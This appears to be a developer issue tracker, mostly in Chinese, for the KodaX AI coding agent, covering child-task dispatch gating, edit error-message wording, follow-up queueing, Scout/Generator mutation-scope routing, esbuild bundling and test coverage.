观察任意真实多模块任务的 KodaX session：

1. `kodax "审查 packages/llm 和 packages/coding 的安全问题"` —— 触发 H1 review-only 路径，Scout 会 fan-out（这条路径正常）
2. `kodax "在 packages/llm、packages/agent、packages/coding 三个独立模块各加一个空函数"` —— 触发 H2 write，但 Generator 不会派 write child（hypothesis-check 硬编码 false）
3. `kodax "重构 task-engine 的 H1/H2 路由逻辑"` —— 触发 managed profile（`requiresBrainstorm + code` 命中），即使是 read-only 调研阶段也拿不到 fan-out 提示

#### Root Cause（已通过 isolated eval 实测确认）

实测证据：`tests/dispatch-prompt-comparison.eval.ts` 在 zhipu-coding / minimax-coding / deepseek 三家 provider 上，**给 LLM 看到 `dispatch_child_task` 工具 + 现有 RULE A/B/C prompt 的隔离环境下，T1（fan-out）任务全部正确触发 3 child，T2（不该派）全部正确不派，T3（context preservation）多数正确**。说明 LLM 知道何时该派——**问题不在 prompt，在 gate**。

现状的 4 层串联 gate（任一层关上即 0 触发）：

**Layer 1 - Controller fanout class gate**（[reasoning.ts:1098-1133](../packages/coding/src/reasoning.ts)）：
- `evidence-scan`（bugfix/investigation read-only）只在 `harnessProfile === 'H0_DIRECT'` 启用，H1/H2 一律关闭
- `module-triage`（lookup）同上
- `hypothesis-check`（write 类）硬编码 `return false`
- 只有 `finding-validation`（review）永远开

**Layer 2 - Profile filter**（[reasoning.ts:1158](../packages/coding/src/reasoning.ts)）：
- `profile === 'tactical'` 一刀切。plan / systemic / brainstorm 任务的 managed profile 直接屏蔽 fan-out

**Layer 3 - H1 工具白名单**（V1 chain 时期分析；FEATURE_193 (v0.7.43) 已 retire 整层）：
- 初步分析以为"H1 Generator 在非 review-only 路径下拿不到 `dispatch_child_task`"，但**实地核对后是误判**：
  - 当时 `H1_READONLY_GENERATOR_ALLOWED_TOOLS` 数组本身已经包含 `dispatch_child_task`（该常量在 FEATURE_193 v0.7.43 退役 V1 Planner / readonly Generator 时被删）
  - 非 review-only / 非 docs-scoped 的默认 H1 路径返回 `undefined`，没有 `allowedTools` 过滤，全工具可用
  - 当时 Generator agent 的 tools 数组无条件包含 `generatorDispatch`（FEATURE_193 v0.7.43 退役 V1 chain agent declarations 时删除）
- 既有测试 `Shard 6d-Q — dispatch_child_task exposed to Scout + Generator only` 已经覆盖这个不变量（FEATURE_193 retire 后测试也已迁移到 Worker）
- **本层无 fix 工作**（A3 移除）。V2 Worker 直接拿全工具集，不走 allow-list 路径。

**Layer 4 - 缺乏 telemetry**（[dispatch-child-tasks.ts](../packages/coding/src/tools/dispatch-child-tasks.ts)）：
- 现有 `onToolUseStart` 已记录 LLM 端的"我要派 child"，但缺乏 child 完成的状态 + 耗时聚合
- 改完无法度量"触发率上升了多少 / 平均耗时 / 有没有过头"
- 解决路径：复用工具内已有的 `ctx.reportToolProgress`（KodaXEvents 标准事件），在入口和出口加结构化标记行，无需引入新类型

#### Proposed Solution（v0.7.28 切片）

**Prompt 层（最小化）**：
- A5b：在 Scout 和 Generator 的 RULE C 后追加 "When NOT to use" 否定清单 4 条（参考 Claude Code / opencode 的 negative-bumper 风格）。**已实测无回归**。
- 不重写 RULE A/B/C 结构（实测说明对国产 coding 模型 RULE 标签是有效 anchor）

**Gate 层（核心修复）**：
- A1：`evidence-scan` 解锁到 H1 + read-only（去掉 `harnessProfile === 'H0_DIRECT'` 限制）
- A2：`hypothesis-check` 解锁到 H2_PLAN_EXECUTE_EVAL（去掉硬 `return false`）
- ~~A3~~：实地核对后**phantom problem**，Generator 一直能 dispatch_child_task，无 fix 工作
- B1：`profile === 'tactical'` 改为对 read-only fanout class 不限制 profile，对 hypothesis-check 仍要求 tactical（精确放开，避免一刀切）

**Telemetry 层（验证手段）**：
- A4：在 `dispatch-child-tasks.ts` 入口和出口通过现有 `ctx.reportToolProgress` 发送结构化标记行（`[dispatch] start childId=... readOnly=...` / `[dispatch] end childId=... status=... duration_ms=...`）。**复用既有 KodaXEvents 通道，零新类型、零新 logger**。session transcript 自动持久化，未来 `grep '\[dispatch\]'` 可聚合"改完之后触发率上升了多少 / 哪些任务派了几个 / 平均跑多久 / 是否过头"。

**Provider/model 行为差异（实测发现）**：
跨 provider × 跨 deepseek 模型档位的 dispatch 行为不完全一致——这是模型本身的特性，不是 prompt 缺陷：
- `zhipu-coding (glm-5.1)` / `minimax-coding (M2.7)` / `deepseek-v4-flash`：T1 fan-out 全部 100% 直接派 child
- `deepseek-v4-pro`：60% 直接 fan-out，40% 先 glob 侦察再下一轮 dispatch（v4-pro 是深度推理档，"scope-first" 是合理特性，**不是漏 dispatch**——延迟一轮而已）
- `deepseek-chat`（已废弃，2026-07-24 deprecate）：40% 直接 fan-out，因模型问题不是 prompt 问题
T3（context preservation 单 child）所有 provider 都有概率走"先 grep 再 dispatch"的多轮路径——这是合理 strategy（先看搜索结果再决定要不要 child），不是回归。

**Follow-up（不在本次切片）**：
- B2：Scout opportunity scan 字段（实测说明非紧急）
- B3：Rule B 的 `≥10 file reads` 数字调整（实测说明 LLM 用语义不用数字，无害）
- A2 pre-Scout 限制：`buildAmaControllerDecision` 用的是 routing heuristic 预测的 `harnessProfile`（不是 Scout 确认值）。本次依靠 Generator role-prompt 里的 post-Scout 二次 gate（[role-prompt.ts:608-610](../packages/coding/src/task-engine/_internal/managed-task/role-prompt.ts)）兜底，但 controller 信号在"routing 预测 H1 / Scout 升 H2"路径上仍是关闭的——后续若 telemetry 数据显示该路径有真实需求，可考虑改为 post-Scout 重算 `activeFanoutClass`

#### Acceptance Criteria

Issue 124 关闭条件：
1. v0.7.28 发布后跑过的真实 session 中，`grep '\[dispatch\] start' ~/.kodax/sessions/*/transcript*` 出现非零结果——证明 telemetry 路径通
2. 上述结果至少覆盖一种之前关闭的路径（H1 read-only 调研 / managed profile 调研 / H2 write hypothesis-check 至少一种）——证明 gate 解锁实际生效
3. 没有 user-reported "误派 child / token 飙升" 回归——证明 R5 风险（过度并行）未兑现

不需要硬性"触发率提升 X%"指标，因为没有可信的 baseline（改之前 telemetry 不存在）。改完用绝对触发数 + 主观体感判断即可。

#### Context

- [reasoning.ts:1098-1186](../packages/coding/src/reasoning.ts)（fan-out class gate + buildAmaControllerDecision）
- [tool-policy.ts:362-394](../packages/coding/src/task-engine/_internal/managed-task/tool-policy.ts)（H1 Generator allowedTools）
- [role-prompt.ts:476-499](../packages/coding/src/task-engine/_internal/managed-task/role-prompt.ts)（Scout dispatch_child_task prompt）
- [role-prompt.ts:572-595](../packages/coding/src/task-engine/_internal/managed-task/role-prompt.ts)（Generator dispatch_child_task prompt）
- [tests/dispatch-prompt-comparison.eval.ts](../tests/dispatch-prompt-comparison.eval.ts)（prompt 实测基线，3 providers × 3 variants × 3 tasks）
- [tests/dispatch-prompt-deepseek-variance.eval.ts](../tests/dispatch-prompt-deepseek-variance.eval.ts)（deepseek 跨模型方差探针：v4-flash 100% / v4-pro 60% / chat 40% 直接 fan-out）

#### References

- FEATURE_067 Child Agent Execution（v0.7.18 完成）
- FEATURE_047 Invisible Adaptive Parallelism（v0.7.19 完成）
- FEATURE_052 Dual-Profile AMA Harness and Child Fan-Out Boundaries（v0.7.19 完成）
- 用户反馈：现实际使用中子 Agent 触发频率明显偏低
- 跨家 prompt 风格对比：Claude Code（Agent tool, 4 层结构）、opencode（task tool, "Use 1 / Use multiple" 场景对照）、pi-mono（subagent extension, single/parallel/chain mode 参数）

---

### 122: edit / multi_edit 错误消息在 v0.7.26 过度精简 — 丢失关键信息载体导致 LLM 恢复失败

- **Priority**: Medium
- **Status**: Open
- **Introduced**: v0.7.26
- **Fixed**: -
- **Created**: 2026-04-23
- **Resolved**: -
- **Target Version**: v0.7.27（修复已 commit `4423e0d` 于 KodaX 分支，等待随 v0.7.27 发布）

#### Current Behavior

v0.7.26 在 commit `ef085fc` 里为降低 token 开销对 `edit` / `multi_edit` 的错误消息和工具描述做了精简，但与此同时也把若干**信息载体**（不是脚手架）砍掉了。对**强模型**（Claude Opus / Sonnet / GPT-4 级）影响小，但对**中档模型做 Scout**（Kimi / MiniMax / Zhipu 的 capped-budget 档，正是 AMA 里 Scout 的常见模型）会观察到错误消息不足以帮它自恢复：

- **ambiguous-match 缺具体示例**：原消息 `"(a heading, function name, or distinctive comment)"` 被砍 → LLM 不知道什么算"nearby unique context"，可能选随意文本作为 widen 的依据
- **`"Do NOT just shorten"` 的 scope limiter `"just"` 被砍**：变成 `"(Shorter anchors match more, not fewer.)"` 这类范畴判断 → 可能被 LLM 误应用为"任何场景都不要缩短"
- **not-found 错误丢了第二个备选诊断**：原文里 `"...whitespace drift vs the actual file, OR it was never in the file to begin with"` 的 `OR` 分支被砍 → 当 LLM 实际**幻觉**了 anchor 时，它会无限尝试"再读更宽窗口找精确文本"而永远找不到
- **anchor-consumed 诊断语气削弱**：原文 `"is present in the original file but was consumed by..."` 告诉 LLM "你的 anchor 本来对了，问题在另一个 edit"；精简版 `"anchor was consumed by ..."` 读起来像普通失败
- **ANCHOR WARNING 丢了触发语**：原文 `"If later edits need to reference text an earlier edit overlaps..."` 的前置条件被砍 → 规则从"if-then 识别"变成"plain fact"，触发概率下降
- **UNIQUENESS RULE 丢了具体尺寸和示例**：`"#1 cause"` 框架、`"a 6-line window"` 具体尺寸、`"multi-line block"` 示例都被砍

#### Expected Behavior

错误消息在保持 token 经济的前提下**不丢信息载体**。具体来说，具体示例 / scope limiter / 幻觉备选诊断 / diagnostic framing / 触发条件应该全部保留——纯脚手架（`Either (a) ... or (b) ...` 外壳 / `"on that edit if all matches should change"` 等冗余从句）是可砍的。

一次恢复失败造成的额外 retry 成本（几百至几千 tokens）远大于保留这些信息载体的 per-error 成本（每条错误 <25 tokens）。

#### Reproduction

观察到的触发场景（2026-04-23 实际会话）：

```
✗ [Scout] multi_edit (failed)
  edits[1] old_string not found. ...Re-read the file and retry with a stable anchor.

Scout → read - offset=226 - limit=6   # 窄 6 行重读

✗ [Scout] multi_edit (failed)
  edits[1] matched 2 places. Retry with a unique anchor or set replace_all=true on that edit.
```

Scout 的 6 行窄重读在整文件里产生歧义 anchor；v0.7.26 的错误消息**既没提示窄读陷阱，也没提示 anchor 可能根本不在文件里**，Scout 只能盲猜继续。

#### Root Cause

Commit `ef085fc` 把 V1 精简到 V2 时没区分"信息载体"和"脚手架"，整体砍。具体对照：

| 被砍内容 | 作用类别 | 是否该保留 |
|---|---|---|
| `Either (a) ... or (b) ...` 枚举外壳 | 脚手架 | 可砍 |
| `"on that edit if all matches should change"` 从句 | 脚手架 | 可砍 |
| `"at lines"` → `"lines"` | 脚手架 | 可砍 |
| `"This aborts the whole batch — no edits have been applied"` | 冗余（tool description 已有） | 可砍 |
| **`"(a heading, function name, or distinctive comment)"`** | **信息载体** | **必保留** |
| **`"Do NOT just shorten"` 里的 `just`** | **scope limiter** | **必保留** |
| **`"OR it was never in the file to begin with"`** | **幻觉备选诊断** | **必保留** |
| **`"is present in the original file but was consumed"`** | **diagnostic framing** | **必保留** |
| **ANCHOR WARNING 的 `"If later edits need to reference..."`** | **触发语** | **必保留** |
| **UNIQUENESS RULE 的 `"#1 cause"` / 具体尺寸 / `"multi-line block"`** | **具体示例** | **必保留** |

#### Proposed Solution

已在 commit `4423e0d`（KodaX 分支本地，未发布）里**选择性回填**所有信息载体，保留所有脚手架的精简。应用对象：`edit.ts` + `multi_edit.ts` + `registry.ts`，并同步更新 `edit.test.ts` / `multi-edit.test.ts` 断言。

- 净开销：4 个错误消息 +~280 chars（平均 +70/条），工具描述 +~130 chars（session 级缓存）
- 等价 token：每次错误 <25 tokens
- 验证：29/29 edit+multi_edit 测试绿，`tsc --noEmit` 干净

**关闭条件**：v0.7.27 tag 推出时由 `4423e0d` 随版本发布 → 将本 issue 标为 Resolved，Fixed 字段填 v0.7.27。

#### References

- v0.7.26 原精简 commit: `ef085fc fix(coding): enrich edit / multi_edit errors with locations + narrow-read hints`
- 回填 commit（本地未发布）: `4423e0d fix(coding): restore information-carrying detail in edit/multi_edit error messages (bundled for v0.7.27)`
- 相关文件: `packages/coding/src/tools/{edit,multi-edit,registry}.ts` + 对应 `*.test.ts`
- 原 review 建议（要求"少 token"）：v0.7.26 发布前对话上下文

---

### 120: Skill / Plan-mode 调用路径下流式注入 prompt 失效 — `canQueueFollowUps` 未开启

- **Priority**: High
- **Status**: Open
- **Introduced**: 一直存在（自 v0.6.0 引入队列功能起，非主对话路径就未接入）
- **Fixed**: -
- **Created**: 2026-04-20

- **Update 2026-05-04 (FEATURE_110, v0.7.34)**: plan-mode 路径 1 已整体删除（`runWithPlanMode` / `/plan` slash 命令 / `[planMode, setPlanMode]` state 全部移除），本 issue 现仅剩 skill / prompt 调用一条路径。skill 路径已在 v0.7.24 (Issue 121) 顺手补了 `setCanQueueFollowUps(true)` 包裹（[InkREPL.tsx:6237-6239](../packages/repl/src/ui/InkREPL.tsx#L6237-L6239)），需独立验证是否完全闭合。

- **Original Problem**:

  用户通过 `/skill:...`（例如 `/skill:smart-changelog`）或 plan-mode（已于 v0.7.34 删除）触发 agent 执行期间，在流式过程中按 Enter 想排队追加下一条 prompt，会出现：

  - 输入栏字符被吞（由 [prompt-input-controller.ts:251-252](../packages/repl/src/ui/utils/prompt-input-controller.ts#L251-L252) 无条件 `clear()` 导致）
  - 底部 `QueuedCommandsSurface` 无排队提示
  - 输入栏占位符显示 `Agent is busy...`（不是 `Queue a follow-up...`）

  按占位符映射 [surface-liveness.ts:66-71](../packages/repl/src/ui/view-models/surface-liveness.ts#L66-L71)：`busy` = `isLoading=true` + `canQueueFollowUps=false`。证实 `handleSubmit` 在 [InkREPL.tsx:5849](../packages/repl/src/ui/InkREPL.tsx#L5849) 的 `if (!canQueueFollowUps) return;` 命中，输入被静默丢弃。

- **Context**:

  **三条"agent 执行"路径，只有一条开启队列**：

  | 入口 | 调用 | `canQueueFollowUps` |
  |---|---|---|
  | 普通对话（[InkREPL.tsx:6518](../packages/repl/src/ui/InkREPL.tsx#L6518)） | `runQueueableAgentSequence` → 内部 `setCanQueueFollowUps(true)` | ✅ true |
  | Skill / prompt 调用（[InkREPL.tsx:6349](../packages/repl/src/ui/InkREPL.tsx#L6349) → `executeInvocation` 内 [:5763](../packages/repl/src/ui/InkREPL.tsx#L5763)） | 直接 `runAgentRound` | ❌ false |
  | Plan mode（[InkREPL.tsx:6466](../packages/repl/src/ui/InkREPL.tsx#L6466)） | 直接 `runWithPlanMode` | ❌ false |

  另有 `executeInvocation` 内的 plan-mode 子分支（[InkREPL.tsx:5749-5753](../packages/repl/src/ui/InkREPL.tsx#L5749-L5753)）同样未接入。

  **为什么 v0.7.22/v0.7.23 才被察觉**：代码路径一直是这样。用户升级后开始频繁使用 `/skill:` 命令（如 `smart-changelog`），才撞上这个一直存在的盲区。queue 代码本身自 v0.7.20 未变。

  **另有一条独立路径**（同 issue 另一病灶，当 `isLoading=false` 但屏幕仍在流式时）尚未完全复现，需后续追查——本 issue 先闭合可确诊的这一条。

- **Planned Resolution**: **B-全（修"不丢 + 自动续"）**

  **方向**：不做 v0.7.30/v0.8.0 预告的"REPL substrate 重写"（那是大工），只在 skill / plan-mode 两条旁路上**对齐普通对话路径的队列语义**：

  1. 流式期间允许入队（`canQueueFollowUps=true`）
  2. 本轮结束后自动 drain 队列，每条作为后续对话轮执行

  **改动点**（约 30 行集中在 [InkREPL.tsx](../packages/repl/src/ui/InkREPL.tsx)）：

  1. **新增 helper `drainPendingInputsAsFollowUps`**（紧邻 `runQueueableAgentSequence` 之后）
     - 从 `streamingState.pendingInputs` 取第一条
     - 通过 `stageQueuedPrompt` 补 UI 前置
     - 调 `runQueueableAgentSequence` 用这条作 initialPrompt，它内部会 drain 后续所有

  2. **包一层 `setCanQueueFollowUps(true)` / `finally` `setCanQueueFollowUps(false)` 到 `executeInvocation`**
     - 现有 try/catch 结构保留
     - 外层 finally 关闸
     - 正常返回路径后调 `drainPendingInputsAsFollowUps`；抛错路径不 drain（队列保留到用户下一次提交时 drain，与主路径失败行为一致）

  3. **同样模式应用到 handleSubmit 的 plan-mode 分支**（[InkREPL.tsx:6459-6500](../packages/repl/src/ui/InkREPL.tsx#L6459-L6500)）
     - 在 `setIsLoading(false)` 之前 drain，保证 drain 期间仍有 loading 状态

  **不做的事**（刻意保持边界窄）：
  - 不碰 `runQueueableAgentSequence` 本身
  - 不改 `handleSubmit` 的主结构
  - 不碰 `runAgentRound` / task-engine / 任何 coding 层代码
  - 不做 plan-mode-aware drain（drained follow-ups 走普通 agent round，与主路径一致）

  **与 v0.7.30/v0.8.0 roadmap 的关系**：FEATURE_055 "REPL Substrate Hardening" 会重写整个 submit / queue / surface 层。本补丁是"**撑到 v0.7.30**"的战术修复——集中在两处 wrapper，届时随 InkREPL 被抽薄自然被 prune。

  **测试**：
  - 人工 e2e：`/skill:smart-changelog` 流式中按 Enter → 底部排队提示出现 → 命令结束后自动跑该 prompt
  - plan-mode 同路径验证
  - 回归：`packages/repl/src/ui/utils/queued-prompt-sequence.test.ts` 仍绿（不动 sequence 核心）

---
### 119: Scout 升级 H0→H1 后残留 pre-Scout mutationSurface — Generator 被错误锁为 docs-only

- **Priority**: High
- **Status**: Open
- **Introduced**: v0.7.20（结构性遗留，v0.7.20 修复了 harness/ceiling 两条残留通道后暴露）
- **Fixed**: -
- **Created**: 2026-04-19

- **Original Problem**:

  Scout 把任务从 H0 升级到 H1 后，Generator 的系统提示仍带着 `This H1 run is docs-only. Restrict any edits to documentation artifacts.` 这种约束，导致 Generator 看到用户明确要求（例如"补测试"、"把完成状态挪到对应版本"）也不敢修改测试文件或代码，只能改文档。真实会话中出现过：用户要求补测试 + 同步 FEATURE_LIST.md + 调整版本归属，Scout 已升级到 H1，Generator 仍只做了文档侧编辑、跳过测试。

  本质是 `plan.decision.mutationSurface` 这个字段**同时承担了两个语义**：
  1. Scout **前**：正则启发（`deriveMutationSurface` on original prompt）推出的粗糙上界，给 Scout 当参考
  2. Scout **后**：下游 Generator / fan-out scheduler 读来判断"允许改动面"

  Scout 可以覆盖 `confirmedHarness`（commit `3efdb7b` 已修 clamp bug）和 `upgradeCeiling`（commit `fa4708f` 已修 evaluator 读旧 ceiling），但 `mutationSurface` 从没被 Scout 覆盖过的渠道——升级后仍然是 pre-Scout 的正则残留值。这是"升级后残留"这条主线 bug 的第三条通道。

- **Context**:

  **触发路径**：
  - [packages/coding/src/reasoning.ts:2275](../packages/coding/src/reasoning.ts#L2275) — `deriveMutationSurface` 基于原始 prompt 文本做正则匹配，把 `plan.decision.mutationSurface` 初始化为 `docs-only` 等值
  - [packages/coding/src/task-engine.ts:951-1011](../packages/coding/src/task-engine.ts#L951-L1011) — `applyScoutDecisionToPlan` 只同步 `harnessProfile` 和 `upgradeCeiling`，**从不触碰** `mutationSurface`
  - [packages/coding/src/task-engine.ts:3096-3104](../packages/coding/src/task-engine.ts#L3096-L3104) — Generator 的 `h1MutationGuardance` 读 `decision.mutationSurface`，看到旧的 `docs-only` 就把 Generator 锁死

  **相关下游读点**（同样读 pre-Scout 残留值）：
  - [task-engine.ts:1743-1744](../packages/coding/src/task-engine.ts#L1743-L1744) — fan-out scheduler 判 read-only/docs-only
  - [task-engine.ts:2567, 2578](../packages/coding/src/task-engine.ts#L2567-L2578) — `createRolePrompt` 的 H1 分支
  - [task-engine.ts:2915](../packages/coding/src/task-engine.ts#L2915) — 元数据打印
  - [task-engine.ts:3401](../packages/coding/src/task-engine.ts#L3401) — 传给 `createRolePrompt`

  **相关已修复 commits**（同类 bug 的另外两条通道）：
  - `3efdb7b fix(task-engine): trust Scout routing authority, fix ceiling clamp context-loss bug`
  - `fa4708f fix(task-engine): evaluator prompt uses effective ceiling, not stale heuristic`

  这两个 commit 修了 harness/ceiling 的残留，但漏了 `mutationSurface`。本 issue 闭合最后一条通道。

- **Planned Resolution**:

  **方向**：单一真理源 + 轻推断。不加新字段、不加 validator、不加 retry、不改 Scout prompt。让下游停止信任 Scout 前的启发式字段，改读 Scout 自己的结构化输出。

  **为什么不走"让 Scout 多声明一个字段 + 升级时强制要求"路线**：
  - 违背 KodaX 极简 + 智能哲学，把"LLM 该自己判断"的事变成"schema 枷锁 + retry 循环"
  - 反而把 bug 换方向：未声明时如果 auto-relax 到 `code`，纯 review 任务又会被错误放开
  - Scout 的 `scope` / `reviewFilesOrAreas` / `primaryTask` 已经携带了比"一个 enum 值"更精确的意图信息，不需要再加一个冗余字段

  **具体改动**（半天量）：

  1. **新增纯函数 `inferScoutMutationIntent(scout, primaryTask)`**（约 20 行）
     返回三档：`'review-only'` / `'docs-scoped'` / `'open'`
     - `primaryTask === 'review'` 且 `scope` 为空 → `review-only`
     - `scope ∪ reviewFilesOrAreas` 全部匹配 `*.md`/`docs/`/`CHANGELOG` 等文档路径 → `docs-scoped`
     - 其它 → `open`（默认开放，信任 Scout scope + Evaluator 兜底）

  2. **替换 [task-engine.ts:3096-3104](../packages/coding/src/task-engine.ts#L3096-L3104) 的 `h1MutationGuardance`**
     改读 Scout 的 directive 而非 `decision.mutationSurface`；语气从"restrict/do not mutate"改成"unless ... asks for fixes"的软引导；`open` 档不加任何约束

  3. **迁移或删除另外 4 处下游读点**
     [task-engine.ts:1743-1744, 2567, 2578, 3401](../packages/coding/src/task-engine.ts) — 或迁移到同一推断，或直接删除该分支（依赖 Scout scope + Evaluator 作为自然约束）
     [task-engine.ts:2915](../packages/coding/src/task-engine.ts#L2915) 元数据打印保留，但改为打印 Scout 推断结果

  4. **保留不动的东西**
     - `KodaXManagedScoutPayload` 结构、Scout prompt、validator、parser、persistence schema 全部不动
     - `plan.decision.mutationSurface` 字段本身保留（`reasoning.ts` 内部仍用它推 `topologyCeiling`），只是**下游 H1+ 路径不再读它**
     - `applyScoutDecisionToPlan` 不动（或仅加一条 routing note 声明"下游已走推断"）

  5. **测试**
     - `inferScoutMutationIntent` 纯函数单测（3 档各 1-2 例）
     - 3 个核心回归（task-engine.test.ts）：
       * Scout H0→H1 升级 + 原启发式为 `docs-only` → Generator prompt 不再含"docs-only"字样
       * Scout H1 review 任务（scope 空）→ Generator prompt 含 review-only 软引导
       * Scout H1 纯文档任务（scope 全 .md）→ Generator prompt 含 docs-scoped 软引导
     - 手工 e2e：重跑触发此 bug 的那类 docs + tests 组合任务，确认 Generator 能改 test 文件

  **风险与代价**：
  - Scout `scope` 描述粒度粗时（如 `packages/coding/src`），`isDocsLikePath` 会判失败，推断落 `'open'` → 这是正确行为，不算退化。极简原则下信任 Scout scope 本身 + Evaluator 兜底，不要硬收紧
  - 现有依赖 `decision.mutationSurface === 'docs-only'` 的测试会需要更新（因为下游不再读它）——这反映的是语义修复，不是回归

  **为什么不选其他方案**：
  - ❌ Scout payload 新增 `confirmedMutationSurface` + fail-loud retry：违背极简哲学，加枷锁；retry 烧 token 且体验不自然；弱模型缺省会频繁失败
  - ❌ Scout 升级未声明时 auto-relax 到 `code`：方向错了，会把纯 review 任务错误放开，比现状还危险
  - ❌ 拆 `heuristicMutationSurface` / `mutationSurface` 双字段：结构上更干净，但 7+ 处读点要迁移 + 持久化 schema 扩字段 + 旧快照迁移，scope 太大，收益被推断方案覆盖
  - ❌ 只做最小补丁（Scout 覆盖时同步清 `mutationSurface`）：治标不治本，下次再有"Scout 前 vs Scout 后"冲突字段还会复发

---
### 118: esbuild 打包替代 tsc 直接运行 — 消除运行时模块开销与 React dev 模式

- **Priority**: Medium
- **Status**: Open
- **Introduced**: v0.7.19
- **Created**: 2026-04-17

- **Original Problem**:

  KodaX 使用 `tsc` 编译 + `tsx`/`node` 直接运行，没有 bundling。这导致：

  1. **React development 模式默认加载**：`process.env.NODE_ENV` 在运行时检查，React 加载 `react-reconciler.development.js`。开发模式每次 render 创建 PerformanceMeasure 和 prop diff 追踪对象（heap snapshot 确认每轮 +20万个 string、+54万个 Array、+6万个 PerformanceMeasure），永不释放。当前通过 `--require ./scripts/production-env.cjs` 设 NODE_ENV 绕过，但不如编译期替换干净。
  2. **Source map 字符串占 ~10MB**：tsx 将 source map 以 `data:application/json;base64,...` 内联到内存。
  3. **模块加载 baseline ~85MB**：每个 `.js` 文件是独立模块，V8 维护模块元数据。
  4. **Tiktoken BPE 数据 4 份副本**、**React reconciler 2 份**：模块被多次解析。

  Claude Code 通过 esbuild/Bun bundler 在编译期 `define: { 'process.env.NODE_ENV': '"production"' }` 彻底消除 development 分支，单文件部署，baseline 显著降低。

- **Proposed Fix**:

  使用 esbuild 打包，编译期替换 NODE_ENV，tree-shake 无用代码，合并模块，外置 source map。预期 baseline 从 85MB 降至 40-50MB，同时消除对 `--require` preload 的依赖。

  注意事项：需处理 Node.js 原生模块 external、动态 import（skill 加载、MCP provider）、打包后回归测试。

---


### 110: 缺少 /mcp status 和 /mcp refresh REPL 命令

- **Priority**: Low
- **Status**: Open
- **Introduced**: v0.7.16
- **Fixed**: -
- **Created**: 2026-04-11

- **Original Problem**:
  用户无法在 REPL 中查看 MCP 连接状态（哪些 server 连接成功、哪些失败、catalog 有什么工具），也无法手动刷新 catalog。只能从 prompt context 间接看到 status=idle/ready/error。

- **Context**: 涉及 `packages/repl/src/interactive/commands.ts`。调用 `extensionRuntime.getDiagnostics()` 和 `refreshCapabilityProviders()`。

- **Planned Resolution**: 在 FEATURE_065 范围内添加 `/mcp` 命令（status 子命令 + refresh 子命令）。

---


### 107: harnessProfile 类型命名残留 - H0/H1/H2 应替换为 worker-chain composition

- **Priority**: Medium
- **Status**: Open
- **Introduced**: v0.7.16
- **Fixed**: -
- **Created**: 2026-04-11

- **Original Problem**:
  FEATURE_061 移除了预 Scout 状态机和 Tactical Flow，但 `harnessProfile: 'H0_DIRECT' | 'H1_EXECUTE_EVAL' | 'H2_PLAN_EXECUTE_EVAL'` 类型命名残留在 237 处引用、10 个文件中。这些名字编码的是"哪个预设配置"的思维，而 FEATURE_061 后系统实际运作方式是"Scout 决定需要哪些角色"。

- **Context**:
  `harnessProfile` 字段在以下位置被广泛使用：
  - `types.ts`（5 处）：类型定义
  - `reasoning.ts`（29 处）：路由决策
  - `task-engine.ts`（106 处）：核心引擎
  - `provider-policy.ts`（4 处）：provider 策略
  - `agent.ts`（1 处）：agent 层
  - 各测试文件（~90 处）

  当前 `harnessProfile` 实际上只是一个 worker chain 的标签：
  - `H0_DIRECT` → `[scout]`
  - `H1_EXECUTE_EVAL` → `[generator, evaluator]`
  - `H2_PLAN_EXECUTE_EVAL` → `[planner, generator, evaluator]`

  `buildManagedTaskWorkers` 已经在做 worker chain 映射，harnessProfile 只是触发条件。

- **Planned Resolution**:
  1. 在 `KodaXTaskRoutingDecision` 中用 `workerChain: KodaXTaskRole[]` 替代 `harnessProfile`
  2. 保留 `harnessProfile` 作为 derived label（向后兼容导出类型）
  3. 内部路由逻辑改为基于 `workerChain` 而非 `harnessProfile`
  4. 逐步更新 237 处引用

- **Workaround**: 无需 workaround，当前命名不影响功能正确性。

---
### 106: Managed-task structured worker blocks remain text-coupled and can fail closed on protocol drift
- **Priority**: High
- **Status**: Open
- **Introduced**: v0.7.14
- **Fixed**: -
- **Created**: 2026-04-08

- **Original Problem**:
  Managed-task workers still depend on long visible prose that ends with fenced protocol blocks such as
  `kodax-task-scout`, `kodax-task-contract`, `kodax-task-handoff`, and `kodax-task-verdict`.

  In practice, minor protocol drift can still break orchestration:

  1. evaluator verdicts can be rejected when structured output drifts
  2. planner / scout / handoff blocks can still fail closed on formatting variations
  3. missing protocol blocks can produce blocked runs even when visible content is otherwise useful
  4. malformed worker output can push too much raw text into failure paths, artifacts, or session memory

- **Context**:
  This issue is broader than a single evaluator bug. It is a protocol-layer reliability issue across all managed workers.
  The recent `missing kodax-task-verdict` crash / OOM chain exposed the highest-severity symptom, but the same text-coupled
  design exists for planner, scout, and handoff blocks too.

- **Planned Resolution**:
  Resolve in phases under `FEATURE_059 Managed Task Structured Protocol V2`:

  1. harden all managed parsers to accept the last valid block, JSON variants, and common field aliases
  2. keep protocol-failure UI compact while persisting raw artifacts separately
  3. move toward a dual-track model with separate `visibleText` and `protocolPayload`
  4. eventually let evaluator act as a structured verdict producer instead of relying on a prose-tail block

---


### 082: packages/llm 缺少单元测试
- **Priority**: Low
- **Status**: Open
- **Introduced**: v0.5.21
- **Created**: 2026-03-08

- **Original Problem**:
  `packages/llm` 已经补上了一批 provider / reasoning 相关单元测试，但覆盖仍不完整。当前 issue 已从“完全没有单元测试”收敛为“关键基础层测试覆盖仍然偏薄”。

  当前仍需继续补齐的模块：
  - `providers/base.ts` - Provider 基类行为与回退链
  - `providers/registry.ts` - Provider 注册、配置状态与默认快照
  - `providers/gemini-cli.ts` - Gemini CLI 凭证提取和桥接边界
  - `providers/codex-cli.ts` - Codex CLI 凭证提取和桥接边界
  - `providers/anthropic.ts` / `providers/openai.ts` - 更贴近真实 stream 执行路径的契约测试

- **Expected Behavior**:
  - 测试覆盖率应达到 80%+
  - 至少覆盖：凭证提取、消息转换、SSE 解析、错误处理

- **Impact**: 中等
  - 无法保证代码质量和回归测试
  - 重构时容易引入 bug
  - 新增 provider 时缺乏参考模式

- **Current Coverage**:
  - 已有测试：`reasoning-overrides.test.ts`
  - 已有测试：`providers/anthropic-message-serialization.test.ts`
  - 已有测试：`providers/anthropic-reasoning-capability.test.ts`
  - 已有测试：`providers/capability-profile.test.ts`
  - 已有测试：`providers/openai-reasoning-capability.test.ts`
  - 已有测试：`providers/streaming-robustness.test.ts`

- **Context**:
  - 项目全局测试覆盖要求见 `~/.claude/rules/common/testing.md`
  - IMPROVEMENT_CLI_PROVIDERS.md 中也提到了此问题 (P0)

- **Phase 1 Progress (2026-03-23)**:
  - 新增 `providers/base.test.ts`
  - 新增 `providers/registry.test.ts`
  - 新增 `providers/cli-bridge-providers.test.ts`
